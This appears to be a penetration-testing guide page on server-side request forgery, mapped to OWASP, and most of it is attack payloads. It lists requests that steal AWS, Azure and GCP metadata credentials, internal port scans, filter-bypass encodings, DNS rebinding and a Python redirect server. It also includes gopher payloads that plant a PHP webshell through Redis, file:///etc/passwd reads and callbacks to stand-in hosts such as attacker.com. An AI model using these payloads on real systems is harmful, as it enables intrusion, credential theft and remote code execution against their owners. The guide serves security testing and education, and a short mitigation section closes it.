# Server-Side Request Forgery (SSRF)

> **OWASP Mapping:** WSTG-INPV-19 — Testing for Server-Side Request Forgery
> **OWASP Top 10:** A10:2021 — Server-Side Request Forgery
> **CWE:** CWE-918
> **Detection Risk:** Medium
> **Impact Risk:** Critical

---

## Strategic Overview

Server-Side Request Forgery (SSRF) occurs when an attacker can induce the server-side application to make HTTP requests to an arbitrary domain of the attacker's choosing. SSRF earned its own category in the OWASP Top 10 2021 (A10) due to the proliferation of cloud environments where metadata endpoints provide credential material, and the increasing adoption of microservices architectures where internal services trust requests from other internal hosts.

The core danger: the server acts as a proxy, and its requests carry the implicit trust of the internal network. An SSRF vulnerability transforms a web application into a gateway to internal infrastructure, cloud metadata services, and backend APIs that were never intended to be externally accessible.

Common vulnerable functionality includes:

- URL fetching features (link previews, URL imports, webhook delivery)
- PDF/image generation from user-supplied URLs
- File import from remote locations
- API integrations that accept user-controlled URLs
- RSS/Atom feed parsers
- SVG rendering engines

## Technical Deep-Dive

### Basic SSRF: Accessing Internal Services

The simplest SSRF targets internal network addresses that are not reachable from the internet.

**Testing for basic SSRF:**

```
# Target localhost services
GET /api/fetch?url=http://127.0.0.1/ HTTP/1.1
GET /api/fetch?url=http://localhost/ HTTP/1.1
GET /api/fetch?url=http://0.0.0.0/ HTTP/1.1

# Target internal network ranges
GET /api/fetch?url=http://10.0.0.1/ HTTP/1.1
GET /api/fetch?url=http://172.16.0.1/ HTTP/1.1
GET /api/fetch?url=http://192.168.1.1/ HTTP/1.1

# Internal port scanning
GET /api/fetch?url=http://127.0.0.1:22/ HTTP/1.1
GET /api/fetch?url=http://127.0.0.1:3306/ HTTP/1.1
GET /api/fetch?url=http://127.0.0.1:6379/ HTTP/1.1
GET /api/fetch?url=http://127.0.0.1:8080/ HTTP/1.1
GET /api/fetch?url=http://127.0.0.1:9200/ HTTP/1.1
```

**Identifying SSRF entry points — common parameters:**

```
url=
uri=
path=
dest=
redirect=
website=
proxy=
feed=
src=
img=
imageurl=
return=
callback=
```

### Cloud Metadata SSRF

Cloud metadata services are the highest-value SSRF targets because they expose temporary credentials, configuration data, and instance identity information.

**AWS IMDSv1 (no authentication required):**

```
# Instance identity
http://169.254.169.254/latest/meta-data/

# IAM role credentials (the crown jewel)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/[ROLE-NAME]

# User data (often contains secrets)
http://169.254.169.254/latest/user-data/

# Full credential extraction chain:
# Step 1: Get role name
GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
# Response: my-ec2-role

# Step 2: Get credentials
GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/my-ec2-role
# Response: AccessKeyId, SecretAccessKey, Token
```

**AWS IMDSv2 (requires PUT with header — harder to exploit via SSRF):**

```
# IMDSv2 requires a token obtained via PUT request
# Most basic SSRF won't work, but gopher:// or CRLF injection can
# Step 1: Get token (requires PUT + custom header)
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600

# Step 2: Use token
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/
X-aws-ec2-metadata-token: [TOKEN]
```

**Azure Instance Metadata Service:**

```
# Azure IMDS requires Metadata: true header
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/

# If header injection is possible:
GET /fetch?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01%0d%0aMetadata:%20true
```

**GCP Metadata:**

```
# GCP requires Metadata-Flavor: Google header (or v1beta1 path)
http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/project/project-id
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Legacy endpoint (no header required)
http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token
```

### SSRF Attack Vectors

**URL parameters:**

```
POST /api/preview HTTP/1.1
Content-Type: application/json

{"url": "http://169.254.169.254/latest/meta-data/"}
```

**Webhook delivery:**

```
POST /settings/webhooks HTTP/1.1
Content-Type: application/json

{"endpoint": "http://127.0.0.1:6379/", "events": ["order.created"]}
```

**PDF generators (wkhtmltopdf, Puppeteer):**

```html
<!-- HTML submitted for PDF generation -->
<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="800" height="600"></iframe>

<!-- Using JavaScript redirect in PDF context -->
<script>document.location='http://169.254.169.254/latest/user-data/'</script>

<!-- SVG with external reference -->
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="http://internal-server/secret" />
</svg>
```

**Image processors (ImageMagick):**

```
# SVG with SSRF
push graphic-context
viewbox 0 0 640 480
image over 0,0 0,0 'http://169.254.169.254/latest/meta-data/iam/security-credentials/'
pop graphic-context
```

### Protocol Smuggling

When the application does not restrict URL schemes, alternative protocols can access local resources.

```
# File protocol — read local files
file:///etc/passwd
file:///etc/hosts
file:///proc/self/environ
file:///C:/Windows/win.ini

# Gopher protocol — send arbitrary TCP data
# Useful for attacking Redis, Memcached, SMTP
gopher://127.0.0.1:6379/_SET%20pwned%20true%0D%0A
gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/var/www/html%0D%0ACONFIG%20SET%20dbfilename%20shell.php%0D%0ASET%20payload%20%22%3C%3Fphp%20system%28%24_GET%5B%27cmd%27%5D%29%3B%3F%3E%22%0D%0ASAVE%0D%0A

# Dict protocol — interact with dict services, Redis
dict://127.0.0.1:6379/INFO

# FTP protocol
ftp://127.0.0.1/

# LDAP protocol
ldap://127.0.0.1/
```

### SSRF Filter Bypass Techniques

**IP address encoding alternatives for 127.0.0.1:**

```
# Decimal encoding
http://2130706433/          # 127*256^3 + 0*256^2 + 0*256 + 1
http://017700000001/        # Octal

# Hex encoding
http://0x7f000001/
http://0x7f.0x0.0x0.0x1/

# Mixed encoding
http://0177.0.0.1/          # Octal first octet
http://0x7f.0.0.1/          # Hex first octet

# IPv6
http://[::1]/
http://[0000::1]/
http://[::ffff:127.0.0.1]/
http://[0:0:0:0:0:ffff:127.0.0.1]/

# Shorthand
http://0/
http://127.1/
http://127.0.1/
```

**DNS rebinding attack:**

```
# Use a DNS rebinding service that alternates between
# attacker IP and 127.0.0.1
http://7f000001.rbndr.us/    # Resolves to 127.0.0.1
http://make-127-0-0-1-rr.1u.ms/

# Custom DNS rebinding:
# 1. Set up DNS server that first resolves to a valid IP
# 2. Server validates the URL (passes check)
# 3. TTL expires, second resolution returns 127.0.0.1
# 4. Server makes request to 127.0.0.1
```

**URL parsing differences:**

```
# Credential section bypass
http://expected-host@evil.com/
http://evil.com#@expected-host/

# URL fragment confusion
http://evil.com#http://expected-host/

# Backslash confusion
http://expected-host\@evil.com/

# Enclosed alphanumerics
http://127.0.0.1 (using Unicode fullwidth characters)
http://ⓔⓧⓐⓜⓟⓛⓔ.ⓒⓞⓜ
```

**Redirect-based bypass:**

```
# Host an open redirect or a redirect page
# Validation checks attacker-controlled URL, but follows redirect to internal
http://attacker.com/redirect?url=http://169.254.169.254/

# Using common URL shorteners
http://bit.ly/[short-link-to-internal]

# HTTP 302 redirect server
# Python redirect server:
from http.server import HTTPServer, BaseHTTPRequestHandler
class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        self.send_header('Location', 'http://169.254.169.254/latest/meta-data/')
        self.end_headers()
HTTPServer(('0.0.0.0', 80), Handler).serve_forever()
```

### Blind SSRF Detection

When the application does not return response content, use out-of-band techniques.

```
# Burp Collaborator
GET /api/fetch?url=http://BURP-COLLABORATOR-SUBDOMAIN.burpcollaborator.net/ HTTP/1.1

# Custom callback server
GET /api/fetch?url=http://attacker-server.com/ssrf-callback HTTP/1.1

# DNS-based detection (when HTTP is blocked)
GET /api/fetch?url=http://ssrf-test.attacker-dns-server.com/ HTTP/1.1

# Timing-based detection
# Compare response times:
# - Request to a fast-responding internal service vs non-existent
# - Request to a port that is open vs closed (connection refused is fast, filtered is slow)
```

### SSRF to RCE Chains

**Redis (port 6379) — write webshell via gopher:**

```
# Generate gopher payload for Redis webshell
# Using Gopherus tool:
gopherus --exploit redis

# Manual gopher payload for Redis:
gopher://127.0.0.1:6379/_FLUSHALL%0D%0ASET%20shell%20%22%3C%3Fphp%20system%28%24_GET%5B'cmd'%5D%29%3B%20%3F%3E%22%0D%0ACONFIG%20SET%20dir%20%2Fvar%2Fwww%2Fhtml%2F%0D%0ACONFIG%20SET%20dbfilename%20shell.php%0D%0ASAVE%0D%0A
```

**Memcached (port 11211) — inject serialized data:**

```
gopher://127.0.0.1:11211/_set%20session:attacker%200%20900%20[LENGTH]%0D%0A[SERIALIZED_PAYLOAD]%0D%0A
```

**Internal APIs without authentication:**

```
# Kubernetes API
http://127.0.0.1:10250/run/default/[pod]/[container]
http://127.0.0.1:10255/pods

# Docker API
http://127.0.0.1:2375/containers/json
http://127.0.0.1:2375/exec/[container-id]/start

# Consul
http://127.0.0.1:8500/v1/kv/?recurse

# Elasticsearch
http://127.0.0.1:9200/_search?q=password
```

### Partial SSRF

When only part of the URL is controllable:

```
# Only path controllable: https://api.internal.com/{user_input}
# Try path traversal
../../../admin/secrets

# Only subdomain controllable: https://{user_input}.internal.com/
# Register attacker domain or use DNS techniques
attacker.com#.internal.com

# Only host controllable with path fixed
# Use @ to set credentials section
attacker.com@internal.com/fixed-path
```

### Burp Suite Methodology

1. **Collaborator for OOB SSRF:** Insert Collaborator URLs in every parameter that might trigger server-side requests. Check for DNS and HTTP interactions.
2. **Repeater for manual testing:** Iterate through bypass techniques against identified SSRF candidates.
3. **Scanner SSRF checks:** Burp Scanner automatically tests for SSRF with Collaborator payloads. Review "Out-of-band" issues in the scan results.
4. **Intruder for port scanning:** Use SSRF to enumerate internal ports by fuzzing the port number and observing response differences.

## Detection & Mitigation Awareness

**Common defenses and their weaknesses:**

| Defense | Bypass Approach |
|---------|----------------|
| Blocklist of IPs (127.0.0.1) | Alternative encodings, DNS rebinding |
| URL scheme whitelist (http/https only) | Redirect to file:// or gopher:// |
| Regex-based URL validation | URL parsing inconsistencies |
| DNS resolution check | DNS rebinding (TOCTOU) |
| Response content filtering | Blind SSRF via OOB channels |

**Effective mitigations (know what stops you):**

- Allowlist of permitted domains/IPs
- Disable unnecessary URL schemes at the HTTP client level
- Use a dedicated egress proxy that blocks internal ranges
- IMDSv2 enforcement (requires PUT with custom header)
- Network segmentation preventing application servers from reaching metadata services

**Detection indicators:**

- Outbound requests to RFC 1918 addresses from web application
- DNS lookups for metadata service IPs
- Unusual outbound connections from web servers to internal ports
- High volume of failed outbound connections (port scanning behavior)

## Cross-References

- [Cloud Metadata Exploitation](../14-post-exploitation/cloud-metadata-exploitation.md) — post-exploitation use of stolen cloud credentials
- [Header Injection](../06-injection-attacks/header-injection.md) — CRLF injection enabling SSRF header manipulation
- [XXE Attacks](xxe.md) — XXE as an SSRF vector via external entity resolution

## References

- OWASP Testing Guide: WSTG-INPV-19
- OWASP Top 10 2021: A10 Server-Side Request Forgery
- PortSwigger Web Security Academy: SSRF
- AWS IMDSv2 Documentation
- Gopherus Tool: https://github.com/tarunkant/Gopherus
- Orange Tsai — "A New Era of SSRF" (BlackHat USA 2017)
